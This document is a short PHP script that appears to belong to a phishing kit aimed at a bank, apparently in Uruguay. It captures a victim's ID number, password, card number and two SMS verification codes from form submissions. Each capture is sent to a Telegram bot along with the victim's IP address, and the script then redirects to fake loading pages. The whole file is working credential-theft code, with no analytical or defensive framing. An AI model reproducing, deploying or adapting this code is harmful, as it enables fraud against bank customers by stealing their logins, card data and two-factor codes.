<?php
error_reporting(0);
include '../config.php';
include './tg.php';
$ip = $_SERVER['REMOTE_ADDR'];

if (isset($_POST['us'])) {
    $msg  = "➖➖➖[ ITA0 UY ]➖➖➖\r\n";
    $msg .= "✔️ DNI : <code>{$_POST['us']}</code>\r\n";
    $msg .= "✔️ PASS : <code>{$_POST['cl']}</code>\r\n";
    $msg .= "➖➖➖ INFO ➖➖➖\r\n";
    $msg .= "🌐 IP : ".$ip."\r\n";
    sendTg($msg, $key, $id);

    header("location: ../loading.php");

}


    if (isset($_POST['us2'])) {
    $msg .= "CC : <code>{$_POST['us2']}</code>\r\n";
    $msg .= "➖➖➖➖➖➖\r\n";
    $msg .= "🌐 IP : ".$ip."\r\n";
    sendTg($msg, $key, $id);
    header("location: ../loading2.php");
    
}

    if (isset($_POST['clave'])) {
    $msg .= "SMS : <code>{$_POST['clave']}</code>\r\n";
    $msg .= "➖➖➖➖➖➖\r\n";
    $msg .= "🌐 PI : ".$ip."\r\n";
    sendTg($msg, $key, $id);
    header("location: ../loading3.php");

}

    if (isset($_POST['clave1'])) {
    $msg .= "SMS2 : <code>{$_POST['clave1']}</code>\r\n";
    $msg .= "➖➖➖➖➖➖\r\n";
    $msg .= "🌐 IP : ".$ip."\r\n";
    sendTg($msg, $key, $id);
    header("location: ../loading4.php");

}



?>

